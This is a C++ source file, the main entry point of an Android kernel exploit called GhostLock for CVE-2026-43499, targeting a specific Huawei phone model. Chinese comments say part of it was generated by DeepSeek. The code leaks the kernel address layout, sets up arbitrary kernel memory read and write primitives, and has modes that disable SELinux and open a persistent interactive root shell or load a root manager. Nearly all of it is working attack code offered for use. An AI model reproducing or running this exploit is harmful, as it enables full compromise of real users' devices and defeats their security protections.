// 部分代码由deepseek生成
// GhostLock（CVE-2026-43499）for BRE-AL80（华为畅享70X）
#include <algorithm>
#include <sys/types.h>
#include <unistd.h>
#include <cstdlib>
#include <cerrno>
#include <csignal>
#include <fstream>
#include "tools.h"
#include "const.h"
#include "prim/prim.h"
#include "selinux/const.h"
#include "signal/sig_handler.h"
#include <cstring>
#include "poc/pocmodes.h"
using std::string, std::cout, std::endl;

int main(int argc, char **argv) {
    if (argc > 1 && !strcmp(argv[1], "--client")) return xyao_client_main(argc, argv);
    if (argc > 1 && !strcmp(argv[1], "--verify")) return xyao_verify_main();
    // 禁用 stdout 缓冲，确保通过 adb shell 非交互管道执行时每条日志都能实时回显。
    setvbuf(stdout, nullptr, _IONBF, 0);
    // XYAO POC 模式：把已验证的一整套运行参数设为默认（不覆盖用户已设的 env）
    const bool is_poc_mode = getenv("XYAO_POC_CHECK") || getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR");
    if (is_poc_mode) {
        setenv("SHIFT_ALL", "80000", 0);
        setenv("DELTA", "0", 0);
        setenv("SKIP_ZERO_WRITE", "1", 0);
        setenv("E4C_NICE0", "1", 0);
        setenv("NO_GATE_LOG", "1", 0);
    }
    xyao_timing_begin();
    Print print("启动");
    const bool leak_only = getenv("LEAK_ONLY") != nullptr;
    if (!leak_only) {
        const char *mode = "self-check";
        if (getenv("XYAO_ROOT_MGR")) mode = "root-mgr (BakaSU late-load)";
        else if (getenv("XYAO_POC_SHELL")) mode = "poc-shell (持久化root终端)";
        else if (getenv("XYAO_POC_CHECK")) mode = "poc-check (权限查验)";
        else if (getenv("ROOTSHELL")) mode = "rootshell (直接交互终端)";
        else if (getenv("READ_LINK")) mode = "read-mem";
        else if (getenv("WRITE_LINK")) mode = "write-mem";
        print("GhostLock-XYAO 启动 | 模式=", mode, " | PID=", getpid(),
              " | 详细调试=", (poc_verbose() ? "开启(XYAO_VERBOSE=1)" : "关闭(设 XYAO_VERBOSE=1 可看底层追踪)"));
        ptime();
        if (is_poc_mode) {
            auto env_or = [](const char *k, const char *def) {
                const char *v = getenv(k);
                return (v && *v) ? v : def;
            };
            print("运行参数: SHIFT_ALL=0x", env_or("SHIFT_ALL", "0"),
                  " | DELTA=", env_or("DELTA", "0"), "us"
                  " | SKIP_ZERO_WRITE=", env_or("SKIP_ZERO_WRITE", "0"),
                  " | E4C_NICE0=", env_or("E4C_NICE0", "0"),
                  " | NO_GATE_LOG=", env_or("NO_GATE_LOG", "0"),
                  " | CLEANUP=", (getenv("XYAO_KEEP_LEAK") ? "跳过(XYAO_KEEP_LEAK=1)" : "开启"));
        }
    }
    //安卓环境强制启用真机方案，REAL=1
    if (access("/system/build.prop", F_OK) == 0) {
        setenv("REAL", "1", 1);
    }
    init_addrs(); //设置函数地址（包含kaslr泄露）
    // 诊断：只做 KASLR/perf 泄露，不构造原语也不消费悬垂 waiter。
    if (leak_only) return 0;
    //注册信号handler
    struct sigaction sa{};
    sa.sa_sigaction = (void (*)(int, siginfo_t *, void *))l11_tramp;
    sa.sa_flags     = SA_SIGINFO | SA_ONSTACK;
    sigemptyset(&sa.sa_mask);
    if (sigaction(SIGUSR1, &sa, nullptr) != 0) {
        print.err("信号 handler (SIGUSR1) 注册失败: ", strerror(errno));
        return 1;
    }

    const char *RL = getenv("READ_LINK"), *WL = getenv("WRITE_LINK"),
    *N = getenv("N"), *V = getenv("V"), *W = getenv("W");
    //读原语
    if (RL && N && W) {
        unsigned long rl = std::stoul(RL, nullptr, 16), n = std::stoul(N), w = std::stoul(W);
        std::vector<unsigned long> data;
        Prim::getInstance().read_rt(rl+slide, data, n, w);
        print("指定地址读取结果 (addr=", ultohex(rl + slide, true), ", count=", n, "):");
        for (size_t i = 0; i < data.size(); ++i) {
            cout << (i ? " " : "  ") << ultohex(data[i], true);
        }
        cout << endl;
    }
    //写原语
    else if (WL && V && W) {
        unsigned long wl = std::stoul(WL, nullptr, 16), v = std::stoul(V, nullptr, 16), w = std::stoul(W);
        Prim::getInstance().write_rt(wl + slide, v + slide, w);
        print("指定地址写入完成 (addr=", ultohex(wl + slide, true), ", val=", ultohex(v + slide, true), ")");
    }
    //交互式root shell
    else if (getenv("ROOTSHELL") || getenv("XYAO_POC_CHECK") || getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR")) hack_selinux_then_root();
    //读写原语自校验
    else selfCheck();
}
